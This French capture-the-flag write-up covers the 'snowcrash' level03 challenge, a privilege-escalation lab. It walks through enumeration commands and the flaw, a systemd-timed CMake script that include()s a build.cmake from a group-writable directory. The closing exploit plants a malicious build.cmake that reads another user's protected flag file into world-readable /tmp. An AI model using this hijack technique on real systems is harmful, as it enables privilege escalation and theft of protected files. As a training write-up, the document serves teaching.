# Level03 — burbclave : exécution de code via include() CMake

## Vulnérabilité
Un timer systemd (burbclave.timer) lance toutes les minutes burbclave.service,
qui exécute `cmake -P /opt/snowcrash/level03/CMakeLists.txt` EN TANT QUE flag03.
Ce CMakeLists fait un include() d'un fichier build.cmake situé dans un dossier
writable par le groupe `burbclave`. include() EXÉCUTE du code CMake. Comme level03
appartient au groupe `burbclave`, on y dépose un build.cmake malveillant exécuté
avec les droits de flag03 → lecture du flag.

## Énumération
$ cat ~/README
Every Burbclave has rules. Find the loophole.

$ find / -user flag03 2>/dev/null
/home/flag03
/etc/burbclave                              # dossier de règles, 700 flag03 → illisible
/opt/snowcrash/level03/CMakeLists.txt       # source lisible !

$ find / -perm -4000 2>/dev/null            # PAS de binaire SUID pour level03
$ sudo -l                                   # "may not run sudo" → pas sudo
→ ni SUID ni sudo : le vecteur est ailleurs.

## Le loophole (dans CMakeLists.txt)
file(READ "/etc/burbclave/burbclave.conf" CONF_CONTENT)
... extrait runtime_base + workspace ...
include(${RESOLVED_BUILD_PATH}/build.cmake)   # chemin = /var/lib/burbclave/staging
→ include() exécute du code CMake depuis un chemin dérivé de la config.

## Les 3 conditions réunies
1. $ id → groups=...,988(burbclave)            # je suis dans le groupe burbclave
2. $ ls -ld /var/lib/burbclave/staging
   drwxrwxr-x root burbclave                    # 775, groupe burbclave → writable par moi
3. $ systemctl cat burbclave.service
   User=flag03
   ExecStart=/usr/bin/cmake -P /opt/snowcrash/level03/CMakeLists.txt
   (burbclave.timer → toutes les 60s ; service en "failed" car build.cmake manquant)

## Exploit
$ cat > /var/lib/burbclave/staging/build.cmake << 'EOF'
file(READ "/home/flag03/.flag" F)
file(WRITE "/tmp/flag03.txt" "${F}")
execute_process(COMMAND chmod 0644 /tmp/flag03.txt)
EOF
